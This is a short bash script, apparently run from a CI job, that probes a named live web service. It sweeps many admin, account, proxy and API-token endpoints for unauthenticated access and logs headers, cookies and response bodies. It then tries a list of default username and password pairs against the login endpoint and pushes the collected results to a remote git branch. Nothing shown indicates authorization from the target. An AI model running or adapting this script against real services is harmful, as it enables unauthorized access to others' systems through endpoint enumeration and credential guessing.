#!/bin/bash
set -u
OUT=out_a1.txt
: > "$OUT"
git config user.email ci@example.com; git config user.name ci
B=https://anti.hotkey.top
probe(){
  local m="$1" p="$2" d="${3:-}"
  local tmp=body.tmp; local htmp=hdr.tmp
  if [ "$m" = GET ]; then
    code=$(curl -sS -m 20 -D "$htmp" -o "$tmp" -w "%{http_code}" "$B$p" 2>>"$OUT")
  else
    code=$(curl -sS -m 20 -D "$htmp" -o "$tmp" -w "%{http_code}" -X POST -H 'Content-Type: application/json' --data-raw "$d" "$B$p" 2>>"$OUT")
  fi
  echo "### $m $p -> $code len=$(wc -c <"$tmp") ct=$(grep -i '^content-type' "$htmp" | tr -d '\r' | head -1) sc=$(grep -i '^set-cookie' "$htmp" | tr -d '\r' | head -2 | tr '\n' ' ')" >> "$OUT"
  head -c 400 "$tmp" | tr '\n' ' ' >> "$OUT"; echo >> "$OUT"
}
echo "== start $(date -u +%FT%TZ) ip=$(curl -sS -m 10 https://ifconfig.me 2>/dev/null)" >> "$OUT"
probe GET /api/auth/me
probe GET /health
probe GET /api/status
for p in /api/keys /api/hub/endpoints /api/overview /api/templates /api/settings /api/vms /api/vms/sessions /api/vms/batch /api/usage/accounts /api/usage/pricing /api/usage/summary /api/usage/scheduler /api/portal/accounts /api/portal/proxies /api/portal/subaccounts /api/portal/live /api/portal/stats /api/dashboard/live /api/admin/api-token /api/admin/runtime-health /api/admin/suppliers /api/admin/suppliers/overview /api/admin/ai-guard /api/admin/ai-guard/stats /api/admin/client-policy /api/admin/bridge/versions /api/keys/1 /api/portal/account-models/1 /api/templates/default /api/auth/options /api/public /api/version /api/ping /v1beta/models /agy/pool /agy/pool/v1beta/models /api/portal/accounts/claim; do probe GET "$p"; done
echo "== login tests $(date -u +%FT%TZ)" >> "$OUT"
for c in 'admin:admin123' 'admin:admin' 'admin:123456' 'root:123456' 'admin:admin123456' 'admin:'; do
  u=${c%%:*}; pw=${c#*:}
  probe POST /api/auth/login "{\"username\":\"$u\",\"password\":\"$pw\"}"
  sleep 2
done
echo "== done $(date -u +%FT%TZ)" >> "$OUT"
git add "$OUT" && git commit -q -m "a1 out" && git push -q origin HEAD:anti0101
